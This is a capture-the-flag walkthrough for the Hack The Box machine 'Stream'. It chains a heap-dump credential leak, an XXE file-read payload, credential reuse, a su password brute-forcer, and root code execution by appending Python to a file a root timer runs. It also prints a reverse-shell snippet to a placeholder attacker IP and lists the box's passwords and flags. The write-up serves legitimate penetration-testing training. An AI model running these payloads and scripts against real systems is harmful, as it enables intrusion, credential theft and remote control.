# Stream (HTB) — Full Walkthrough

**Target:** `10.129.247.123` (`stream`, `api.htb-airport.htb`, `db.htb-airport.htb`)  
**OS:** Linux — Ubuntu 24.04  
**Difficulty:** Medium (Hack The Box, Season 12)  
**Date solved:** 2026-10-28  
**Attacker:** `10.10.14.225` (`tun0`)  
**Theme:** Airport AIDX flight-leg ingestion pipeline: FastAPI → Kafka → ClickHouse, with a Spring Boot gateway

> **Active machine notice:** Keep this walkthrough private while Stream is active on HTB. Flags and some passwords are per-instance.

## Flags

```text
user.txt: da8908b323251cdcd9866b2f220618f0   (martin_cole)
root.txt: a6bd39cd26458a56b2074c1ba79dbd07   (root)
```

## Attack chain

```text
nmap
  -> api.htb-airport.htb (Spring Boot)
  -> /actuator/heapdump
  -> ClickHouse creds (svc_events)
  -> db.htb-airport.htb (ClickHouse HTTP :8123)
  -> inspect partner_feed schema
  -> XXE through the AIDX parser (lxml resolve_entities=True)
  -> read Kafka server.properties
  -> ssh svc-infra
  -> weak local password for martin_cole
  -> user.txt
  -> Kopia repo in ~/backups -> ClickHouse logs
  -> default ClickHouse password
  -> FILE-write grant -> overwrite DLQ formatter
  -> root timer executes it
  -> root.txt
```

---

## 1. External recon

Start with a full TCP scan:

```bash
nmap -Pn -p- --min-rate 2000 -T4 10.129.247.123
```

```text
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
8081/tcp  open  blackice-icecap
43809/tcp open  unknown
```

Service/version detection:

```bash
nmap -Pn -sCV -p22,80,8081,43809 10.129.247.123
```

```text
22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.19
80/tcp    open  http     nginx 1.24.0 (Ubuntu)
8081/tcp  open  http     Uvicorn
43809/tcp open  tcpwrapped
```

Notes:

- Port **22**: OpenSSH; passwords are accepted.
- Port **80**: nginx. The default response is a `301` to `http://api.htb-airport.htb/`.
- Port **8081**: a FastAPI/Uvicorn service called “AIDX flight-leg ingest”.
- Port **43809**: accepts TCP then immediately closes. Every probe (HTTP, TLS, ClickHouse native, idle) failed. It is a red herring and not needed for the solve.

A quick UDP top-100 scan found nothing useful.

---

## 2. Virtual host enumeration

nginx routes by the `Host` header. Two vhosts matter:

```bash
curl -s -i http://10.129.247.123/ -H 'Host: api.htb-airport.htb'
curl -s -i http://10.129.247.123/ -H 'Host: db.htb-airport.htb'
```

- `api.htb-airport.htb` → Spring Boot “terminal-edge-gateway”.
- `db.htb-airport.htb` → ClickHouse HTTP interface (proxied to `127.0.0.1:8123`).

Because `--resolve` avoids editing `/etc/hosts`, use:

```bash
curl -s --resolve api.htb-airport.htb:80:10.129.247.123 \
  http://api.htb-airport.htb/status
```

```json
{
  "service": "terminal-edge-gateway",
  "status": "operational",
  "version": "1.0.0",
  "node": "tg-edge-01",
  "region": "eu-central-1",
  "upstreams": {
    "flight-data-service": "UP",
    "boarding-control": "UP",
    "gate-assignment": "UP",
    "passenger-manifest": "UP"
  }
}
```

If you prefer hosts entries:

```bash
echo '10.129.247.123 api.htb-airport.htb db.htb-airport.htb' | sudo tee -a /etc/hosts
```

The nginx configuration confirms the backends:

```text
server_name api.htb-airport.htb;   proxy_pass http://127.0.0.1:8080;
server_name db.htb-airport.htb;    proxy_pass http://127.0.0.1:8123;
```

---

## 3. Spring Boot actuator heap dump

The actuator index only exposes one dangerous endpoint:

```bash
curl -s --resolve api.htb-airport.htb:80:10.129.247.123 \
  http://api.htb-airport.htb/actuator
```

```json
{"_links":{
  "self":{"href":"http://api.htb-airport.htb/actuator","templated":false},
  "heapdump":{"href":"http://api.htb-airport.htb/actuator/heapdump","templated":false}
}}
```

Download the heap:

```bash
curl -s --resolve api.htb-airport.htb:80:10.129.247.123 \
  -o heapdump.hprof \
  http://api.htb-airport.htb/actuator/heapdump

ls -lh heapdump.hprof
# -rw-rw-r-- 1 kali kali 60M ... heapdump.hprof
```

Extract printable strings and look for datasource configuration:

```bash
strings -n 6 heapdump.hprof > heapdump.strings
grep -aiE 'jdbc|hikari|DB_USERNAME|DB_PASSWORD|password' heapdump.strings | sort -u | head
```

The important block appears around `com.htb.terminal.config.DataSourceConfig`:

```text
jdbc:h2:mem:terminaldb;MODE=PostgreSQL;DB_CLOSE_DELAY=-1
svc_events
Yl4aCgh4y2PnU
DB_JDBC_URL
DB_USERNAME
DB_PASSWORD
```

Interpretation:

- The Spring Boot app is `com.htb.terminal`, running from `/opt/terminal-api/terminal-api-1.0.0.jar`.
- It uses an **in-memory H2** database (`terminaldb`), so the H2 credential itself is not a direct network login.
- The username/password are **reused** by the ClickHouse service.

Optional tooling: `JDumpSpider`, `jhat`, or Eclipse MAT can parse the HPROF more thoroughly, but `strings` is enough here.

---

## 4. ClickHouse enumeration

The `db.htb-airport.htb` vhost is ClickHouse’s HTTP interface. Save a small helper:

```bash
cat > ch.sh <<'EOF'
#!/bin/bash
curl -s --resolve db.htb-airport.htb:80:10.129.247.123 \
  'http://db.htb-airport.htb/?default_format=TabSeparatedWithNames' \
  -u 'svc_events:Yl4aCgh4y2PnU' \
  --data-binary "$1"
EOF
chmod +x ch.sh
```

Confirm access:

```bash
./ch.sh "SELECT version(), currentUser(), hostName()"
```

```text
version()       currentUser()   hostName()
26.8.1.1746     svc_events      stream
```

Enumerate databases and tables:

```bash
./ch.sh "SHOW DATABASES"
./ch.sh "SHOW TABLES FROM partner_feed"
```

```text
partner_feed

flightleg_json
flightleg_json_kafka
flightleg_json_mv
flightleg_raw
flightleg_raw_kafka
flightleg_raw_mv
```

Inspect the schema:

```bash
./ch.sh "SHOW CREATE TABLE partner_feed.flightleg_raw_kafka"
./ch.sh "SHOW CREATE TABLE partner_feed.flightleg_json_kafka"
./ch.sh "SHOW CREATE TABLE partner_feed.flightleg_json_mv"
```

Key settings:

```text
flightleg_raw_kafka:
  ENGINE = Kafka
  kafka_broker_list = 'localhost:9092'
  kafka_topic_list = 'aidx.flightleg.raw.v1'
  kafka_format = 'RawBLOB'

flightleg_json_kafka:
  ENGINE = Kafka
  kafka_topic_list = 'aidx.flightleg.json.v1'
  kafka_format = 'JSONAsString'
```

So the pipeline is:

```text
POST /feeds/aidx
  -> Kafka aidx.flightleg.raw.v1
  -> parser_worker (Python, lxml)
  -> Kafka aidx.flightleg.json.v1
  -> ClickHouse flightleg_json
```

Check grants:

```bash
./ch.sh "SHOW GRANTS"
```

```text
GRANT SELECT, INSERT ON partner_feed.* TO svc_events
```

The account is narrow, but `SELECT` is enough to read the parser’s output.

---

## 5. The AIDX ingest API

Port 8081 identifies itself:

```bash
curl -s http://10.129.247.123:8081/
```

```json
{
  "service":"AIDX flight-leg ingest",
  "what":"Accepts AIDX XML for processing",
  "how":{"method":"POST","path":"/feeds/aidx",
         "content_type":"application/xml","max_bytes":262144},
  "required_elements":["IATA_AIDX_FlightLegNotifRQ","Originator","FlightLeg","LegIdentifier"],
  "note":"Ingest does not parse. Full validation happens downstream.",
  "health":"GET /health"
}
```

The OpenAPI spec:

```bash
curl -s http://10.129.247.123:8081/openapi.json | python3 -m json.tool
```

Only two routes matter: `GET /health` and `POST /feeds/aidx`.

A minimal accepted document:

```xml
<?xml version="1.0"?>
<IATA_AIDX_FlightLegNotifRQ>
  <Originator>test</Originator>
  <FlightLeg>
    <LegIdentifier>1</LegIdentifier>
  </FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
```

```bash
curl -s http://10.129.247.123:8081/feeds/aidx \
  -X POST -H 'Content-Type: application/xml' --data-binary @test.xml
# {"accepted":true,"topic":"aidx.flightleg.raw.v1"}
```

The root endpoint’s note is the hint: the ingest API does **not** parse the XML. The downstream worker does. The worker is where the XML parser lives.

---

## 6. XXE through the downstream parser

### 6.1 Find the observation point

Because the parser writes normalized JSON into ClickHouse, every accepted message becomes queryable:

```bash
./ch.sh "SELECT event FROM partner_feed.flightleg_json ORDER BY ingested DESC LIMIT 1 FORMAT Vertical"
```

The parsed event has a useful shape:

```json
{
  "message_type": "IATA_AIDX_FlightLegNotifRQ",
  "originator": null,
  "leg": {
    "ufi": { "...": null },
    "operational_status": null,
    "times": {},
    "all_fields": {
      "LegIdentifier": "1"
    }
  }
}
```

`all_fields` keeps **every** child element and text node of `FlightLeg`. That is the exfiltration channel: put the entity reference in a `FlightLeg` child, and the resolved file content is stored verbatim in `all_fields`.

An entity placed in `<Originator>` is **not** retained (the parser reads the `Code` attribute, not the text), so it produces no output. This is the usual first mistake.

### 6.2 Payload

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE IATA_AIDX_FlightLegNotifRQ [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<IATA_AIDX_FlightLegNotifRQ>
  <Originator>test</Originator>
  <FlightLeg>
    <MarkerNonce>UNIQUE123</MarkerNonce>
    <LegIdentifier>&xxe;</LegIdentifier>
  </FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
```

Submit it:

```bash
curl -s http://10.129.247.123:8081/feeds/aidx \
  -X POST -H 'Content-Type: application/xml' --data-binary @xxe.xml
# {"accepted":true,"topic":"aidx.flightleg.raw.v1"}
```

Read the result from ClickHouse:

```bash
./ch.sh "SELECT JSONExtractString(event,'leg','all_fields','LegIdentifier') \
FROM partner_feed.flightleg_json \
WHERE JSONExtractString(event,'leg','all_fields','MarkerNonce')='UNIQUE123'"
```

`/etc/passwd` output (trimmed):

```text
root:x:0:0:root:/root:/bin/bash
...
svc-infra:x:1000:1000:,,,:/home/svc-infra:/bin/bash
clickhouse:x:996:987::/nonexistent:/bin/false
martin_cole:x:1001:1001:,,,:/home/martin_cole:/bin/bash
```

The parser ran as UID 1000 (`/proc/self/status` confirms:

```text
Uid: 1000 1000 1000 1000
```

so `/etc/shadow` and other root-only files are **not** readable.

### 6.3 Read Kafka configuration

A useful next file is the Kafka broker configuration:

```text
/opt/kafka_2.13-4.3.1/config/server.properties
```

Change the entity target and submit again:

```xml
<!ENTITY xxe SYSTEM "file:///opt/kafka_2.13-4.3.1/config/server.properties">
```

The stored output contains:

```text
listeners=PLAINTEXT://127.0.0.1:9092,SASL_PLAINTEXT://127.0.0.1:9094,CONTROLLER://127.0.0.1:9093
...
sasl.enabled.mechanisms=PLAIN
listener.name.sasl_plaintext.plain.sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required \
  user_svc_infra="Ny2hdpme$bwT3";
```

Credentials:

```text
svc_infra : Ny2hdpme$bwT3
```

The Kafka SASL credential is reused as the Linux password for `svc-infra`.

### 6.4 Helper script

A small reusable reader makes the rest easier:

```python
#!/usr/bin/env python3
import sys, time, uuid, urllib.request, base64

TARGET = 'http://10.129.247.123:8081/feeds/aidx'
CH = 'http://10.129.247.123/'
AUTH = 'Basic ' + base64.b64encode(b'svc_events:Yl4aCgh4y2PnU').decode()

def ch(query):
    req = urllib.request.Request(
        CH, data=query.encode(),
        headers={'Authorization': AUTH, 'Host': 'db.htb-airport.htb'})
    with urllib.request.urlopen(req, timeout=30) as r:
        return r.read().decode('utf-8', 'replace')

def read_file(path):
    nonce = 'n' + uuid.uuid4().hex[:12]
    xml = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE IATA_AIDX_FlightLegNotifRQ [<!ENTITY xxe SYSTEM "file://{path}">]>
<IATA_AIDX_FlightLegNotifRQ>
<Originator>test</Originator>
<FlightLeg>
<MarkerNonce>{nonce}</MarkerNonce>
<LegIdentifier>&xxe;</LegIdentifier>
</FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>'''
    req = urllib.request.Request(
        TARGET, data=xml.encode(), headers={'Content-Type': 'application/xml'})
    urllib.request.urlopen(req, timeout=20).read()
    for _ in range(20):
        time.sleep(2)
        q = (f"SELECT JSONExtractString(event,'leg','all_fields','LegIdentifier') "
             f"FROM partner_feed.flightleg_json "
             f"WHERE JSONExtractString(event,'leg','all_fields','MarkerNonce')='{nonce}' "
             f"LIMIT 1 FORMAT TSVRaw")
        out = ch(q)
        if out:
            return out
    return '[no row]'

if __name__ == '__main__':
    for p in sys.argv[1:]:
        print(f'===== {p} =====')
        print(read_file(p))
```

---

## 7. Foothold — SSH as `svc-infra`

```bash
ssh svc-infra@10.129.247.123
# password: Ny2hdpme$bwT3
```

```text
uid=1000(svc-infra) gid=1000(svc-infra) groups=1000(svc-infra),100(users)
svc-infra@stream:~$
```

Home directory:

```bash
ls -la ~
```

```text
drwxrwxr-x 2 svc-infra svc-infra  clickhouse-server
drwxrwxr-x 3 svc-infra svc-infra  .local
```

The pipeline source is world-readable:

```bash
cat /opt/aidx-pipeline/app/aidx_common.py
cat /opt/aidx-pipeline/app/parser_worker.py
cat /opt/aidx-pipeline/app/ingest_api.py
cat /opt/aidx-pipeline/aidx.env
```

This confirms the XXE:

```python
def _plain_parser() -> etree.XMLParser:
    return etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)
```

`parser_worker.py` calls `A.safe_parse(raw)` and publishes each leg to
`aidx.flightleg.json.v1`. `aidx_common.py`’s `_el_to_dict()` keeps every
attribute, child, and text node under `all_fields` — exactly the exfil channel
used above.

Environment file:

```text
KAFKA_BOOTSTRAP=localhost:9092
RAW_TOPIC=aidx.flightleg.raw.v1
JSON_TOPIC=aidx.flightleg.json.v1
DLQ_TOPIC=aidx.flightleg.dlq.v1
GROUP_ID=aidx-parser
INGEST_HOST=0.0.0.0
INGEST_PORT=8081
MAX_BYTES=262144
```

Relevant services:

```bash
systemctl list-units --type=service --no-pager | \
  grep -Ei 'stream|aidx|kafka|clickhouse|normal|dlq|api'
```

```text
aidx-ingest.service        loaded active running AIDX ingest API (HTTP -> Kafka raw topic)
aidx-parser.service        loaded active running AIDX parser worker (Kafka raw -> JSON topic)
clickhouse-server.service  loaded active running ClickHouse Server
kafka.service              loaded active running Apache Kafka Distributed Message Broker
terminal-api.service       loaded active running Terminal Edge Gateway API
```

Timers:

```bash
systemctl list-timers --all --no-pager
```

```text
aidx-dlq-drainer.timer -> aidx-dlq-drainer.service   (every 2 minutes)
```

The DLQ unit is the root escalation target:

```bash
systemctl cat aidx-dlq-drainer.service
```

```ini
[Service]
Type=oneshot
User=root
ExecStart=/usr/bin/python3 /opt/ops/dlq_drainer.py
```

And the drainer logic:

```python
FORMATTER = os.environ.get("AIDX_FORMATTER",
                           "/var/lib/clickhouse/user_files/aidx_quarantine.py")

def _format(raw):
    p = subprocess.run(["python3", FORMATTER], input=raw,
                       capture_output=True, check=False)
    ...
```

Every DLQ message causes **root** to execute
`/var/lib/clickhouse/user_files/aidx_quarantine.py`.

---

## 8. Lateral movement — `svc-infra` → `martin_cole`

`martin_cole` owns the user flag, but his home is `drwxr-x---` and not readable
by `svc-infra`.

`su` requires a real TTY. Piping a password through `script` is unreliable: it
reported “Authentication failure” even for a known-correct password. Use
`pty.fork()` instead:

```python
#!/usr/bin/env python3
import pty, os, time, select, sys

def try_pw(user, pw, command="id"):
    pid, fd = pty.fork()
    if pid == 0:
        os.execvp("su", ["su", user, "-c", command])

    buf = b""
    deadline = time.time() + 3
    while time.time() < deadline:
        r, _, _ = select.select([fd], [], [], 0.1)
        if r:
            try:
                buf += os.read(fd, 4096)
            except OSError:
                break
            if b"assword" in buf:
                break

    try:
        os.write(fd, pw.encode() + b"\n")
    except OSError:
        pass

    out = b""
    deadline = time.time() + 2
    while time.time() < deadline:
        r, _, _ = select.select([fd], [], [], 0.1)
        if not r:
            continue
        try:
            chunk = os.read(fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        out += chunk
        if b"uid=" in out or b"failure" in out:
            break

    os.close(fd)
    try:
        os.waitpid(pid, 0)
    except OSError:
        pass
    return out

print(try_pw("martin_cole", "tinkerbell").decode("utf-8", "replace"))
```

Result:

```text
uid=1001(martin_cole) gid=1001(martin_cole) groups=1001(martin_cole),100(users)
```

If the instance password differs, use the same function in a loop over
`rockyou.txt`:

```python
for raw in open("/usr/share/wordlists/rockyou.txt", "rb"):
    pw = raw.rstrip(b"\r\n").decode("utf-8", "replace")
    if pw and b"uid=" in try_pw("martin_cole", pw):
        print("FOUND:", pw)
        break
```

Do **not** spray SSH: this box runs `fail2ban` and will temporarily block port
22 after a few failures. Local `su` attempts do not hit that jail.

Grab the flag:

```bash
su martin_cole
# tinkerbell
cat ~/user.txt
```

```text
da8908b323251cdcd9866b2f220618f0
```

---

## 9. Kopia backup → ClickHouse `default` password

Martin’s home contains a Kopia repository:

```bash
ls -la ~/backups
```

```text
kopia.blobcfg.f
kopia.maintenance.f
kopia.repository.f
p/  q/  s/  x/  _/
```

The local Kopia configuration is already connected and passwordless:

```bash
kopia repository status
kopia snapshot list --all
```

```text
Config file: /home/martin_cole/.config/kopia/repository.config
Storage type: filesystem
Storage config: {"path":"/home/martin_cole/backups", ...}

martin_cole@stream:/home/martin_cole/ch-logs
  2026-08-25 10:21:17 UTC kc43a7ec76aeac204b305df2b777304d1 1.4 MB files:2 dirs:1
```

Restore the snapshot:

```bash
mkdir -p /tmp/restore
kopia snapshot restore kc43a7ec76aeac204b305df2b777304d1 /tmp/restore
ls -la /tmp/restore
```

```text
clickhouse-server.err.log
clickhouse-server.log
```

Search the logs for authentication material:

```bash
grep -rniE 'ALTER USER|IDENTIFIED BY|password' /tmp/restore/
```

The error log contains a malformed query:

```text
Code: 62. DB::Exception: Double quoted string is not closed:
Syntax error: failed at position 1 ("ALTER USER default IDENTIFIED BY 'N3v3rs33nD4T4 ;):
"ALTER USER default IDENTIFIED BY 'N3v3rs33nD4T4 ;.
```

The password is the value before the missing closing quote:

```text
N3v3rs33nD4T4
```

Verify against ClickHouse:

```bash
curl -s --resolve db.htb-airport.htb:80:10.129.247.123 \
  -u 'default:N3v3rs33nD4T4' \
  --data-binary 'SELECT currentUser(), version()' \
  http://db.htb-airport.htb/
```

```text
default 26.8.1.1746
```

Check privileges:

```bash
curl -s --resolve db.htb-airport.htb:80:10.129.247.123 \
  -u 'default:N3v3rs33nD4T4' \
  --data-binary 'SHOW GRANTS' \
  http://db.htb-airport.htb/
```

The `default` user has `FILE` and `SOURCES` grants — arbitrary file access
under ClickHouse’s `user_files` directory.

---

## 10. Root — DLQ formatter trust boundary

### 10.1 The target

Recall:

```text
aidx-dlq-drainer.timer  -> every 2 minutes
aidx-dlq-drainer.service -> User=root
/opt/ops/dlq_drainer.py  -> python3 /var/lib/clickhouse/user_files/aidx_quarantine.py
```

The formatter is normally owned by `clickhouse`, but the `default` DB user can
write to it.

### 10.2 Confirm the write primitive

`INTO OUTFILE` is blocked in this build:

```sql
SELECT 1 INTO OUTFILE '/var/lib/clickhouse/user_files/test.txt';
-- Code: ... INTO_OUTFILE_NOT_ALLOWED
```

The `file()` table function is not blocked:

```sql
INSERT INTO FUNCTION file('cltest.txt','LineAsString') SELECT 'hello-clickhouse';
SELECT * FROM file('cltest.txt','LineAsString');
```

```text
hello-clickhouse
```

### 10.3 Overwrite/append the formatter

`INSERT INTO FUNCTION file(...)` **appends** to an existing file. `TRUNCATE
TABLE file(...)` is a syntax error in ClickHouse 26.8, so the easiest reliable
approach is to append a payload line. The original formatter’s `main()` runs
first, then the appended line executes — still as root.

```sql
INSERT INTO FUNCTION file('aidx_quarantine.py','LineAsString')
SELECT 'import os;open(''/tmp/root.txt'',''w'').write(open(''/root/root.txt'').read());os.chmod(''/tmp/root.txt'',0o644)'
```

Verify the file now ends with the payload:

```sql
SELECT * FROM file('aidx_quarantine.py','LineAsString') FORMAT TSVRaw;
```

### 10.4 Trigger the drainer

Produce any message to the DLQ topic as `svc-infra`:

```bash
echo trigger | /opt/kafka_2.13-4.3.1/bin/kafka-console-producer.sh \
  --bootstrap-server 127.0.0.1:9092 \
  --topic aidx.flightleg.dlq.v1
```

Check the timer:

```bash
date -u
systemctl list-timers aidx-dlq-drainer.timer --no-pager
```

Within two minutes, the root timer runs the formatter. Read the flag:

```bash
cat /tmp/root.txt
```

```text
a6bd39cd26458a56b2074c1ba79dbd07
```

A reverse shell or SUID bash payload works the same way if you prefer an
interactive root shell:

```python
import os,socket,subprocess
s=socket.socket(); s.connect(("<KALI_IP>",4444))
[os.dup2(s.fileno(),f) for f in (0,1,2)]
subprocess.call(["/bin/sh","-i"])
```

---

## 11. Cleanup

The formatter was modified, so restore it exactly.

1. Save the original before touching it:

```bash
curl -s --resolve db.htb-airport.htb:80:10.129.247.123 \
  -u 'default:N3v3rs33nD4T4' \
  --data-binary "SELECT * FROM file('aidx_quarantine.py','LineAsString') FORMAT TSVRaw" \
  http://db.htb-airport.htb/ > aidx_quarantine.orig.py
```

2. Upload a pristine copy into `user_files`:

```bash
curl -s -u 'default:N3v3rs33nD4T4' \
  --resolve db.htb-airport.htb:80:10.129.247.123 \
  --data-binary @aidx_quarantine.orig.py \
  "http://db.htb-airport.htb/?query=INSERT%20INTO%20FUNCTION%20file('aidx_quarantine.orig','LineAsString')%20FORMAT%20LineAsString"
```

3. Append a cleanup line to the modified formatter:

```python
import shutil, os
shutil.copyfile('/var/lib/clickhouse/user_files/aidx_quarantine.orig',
                '/var/lib/clickhouse/user_files/aidx_quarantine.py')
os.chown('/var/lib/clickhouse/user_files/aidx_quarantine.py', 996, 987)
os.chmod('/var/lib/clickhouse/user_files/aidx_quarantine.py', 0o644)
for p in ['/tmp/root.txt',
          '/var/lib/clickhouse/user_files/aidx_quarantine.orig',
          '/var/lib/clickhouse/user_files/cltest.txt']:
    try: os.remove(p)
    except OSError: pass
```

Append it with `FORMAT LineAsString`:

```bash
curl -s -u 'default:N3v3rs33nD4T4' \
  --resolve db.htb-airport.htb:80:10.129.247.123 \
  --data-binary @cleanup_line.py \
  "http://db.htb-airport.htb/?query=INSERT%20INTO%20FUNCTION%20file('aidx_quarantine.py','LineAsString')%20FORMAT%20LineAsString"
```

Trigger one more DLQ message and wait for the timer. Verify:

```bash
curl -s -u 'default:N3v3rs33nD4T4' \
  --resolve db.htb-airport.htb:80:10.129.247.123 \
  --data-binary "SELECT * FROM file('aidx_quarantine.py','LineAsString') FORMAT TSVRaw" \
  http://db.htb-airport.htb/ > restored.py

diff aidx_quarantine.orig.py restored.py   # no differences
```

Also clean up:

```bash
rm -rf /tmp/restore
rm -f /tmp/t.py /tmp/root.txt
```

The injected ClickHouse rows can be removed with the `default` user:

```sql
ALTER TABLE partner_feed.flightleg_json
  DELETE WHERE ingested >= '2026-10-28 11:28:00';
ALTER TABLE partner_feed.flightleg_raw
  DELETE WHERE ingested >= '2026-10-28 11:28:00';
```

(Adjust the timestamp to your session; do not delete the seeded records.)

Kafka topics were left intact. No services or timers were disabled.

---

## 12. Pitfalls and notes

- **XXE placement matters.** The parser only preserves `FlightLeg` children
  under `all_fields`. An entity in `<Originator>` text is dropped because the
  parser reads the `Code` attribute instead.
- **The pipeline is asynchronous.** Wait a few seconds, then query
  `flightleg_json` by your unique marker. Do not assume the request itself
  returns the file content.
- **`su` needs a TTY.** `printf pw | su ...` and `printf pw | script -q -c
  "su ..."` both failed in testing. `pty.fork()` worked reliably.
- **`fail2ban` is running as root.** SSH password spraying will block port 22
  for a while. Use local `su` checks.
- **ClickHouse `file()` appends.** `TRUNCATE TABLE file(...)` is not supported.
  Append after the original `main()` or write a new file and restore
  afterwards.
- **Port 43809 is a red herring.** It never returned a banner and was not used.
- **Heap dump size.** The first dump was ~60 MB; the live heap grows, so later
  dumps can be larger. `strings` is enough; no full MAT analysis is required.
- **Flags are instance-specific.** Service passwords may also vary between
  deployments.

## 13. Quick reference

```text
Target       10.129.247.123
Vhosts       api.htb-airport.htb, db.htb-airport.htb
Ingest       http://10.129.247.123:8081/feeds/aidx
Actuator     http://api.htb-airport.htb/actuator/heapdump
ClickHouse   http://db.htb-airport.htb/  (proxied to 127.0.0.1:8123)

svc_events   Yl4aCgh4y2PnU          ClickHouse (from heap dump)
svc-infra    Ny2hdpme$bwT3          SSH (Kafka SASL)
martin_cole  tinkerbell             local su / SSH
default      N3v3rs33nD4T4          ClickHouse admin (Kopia logs)

Formatter    /var/lib/clickhouse/user_files/aidx_quarantine.py
Timer        aidx-dlq-drainer.timer (root, every 2 min)
DLQ topic    aidx.flightleg.dlq.v1
```

## 14. Flags

```text
user.txt: da8908b323251cdcd9866b2f220618f0
root.txt: a6bd39cd26458a56b2074c1ba79dbd07
```
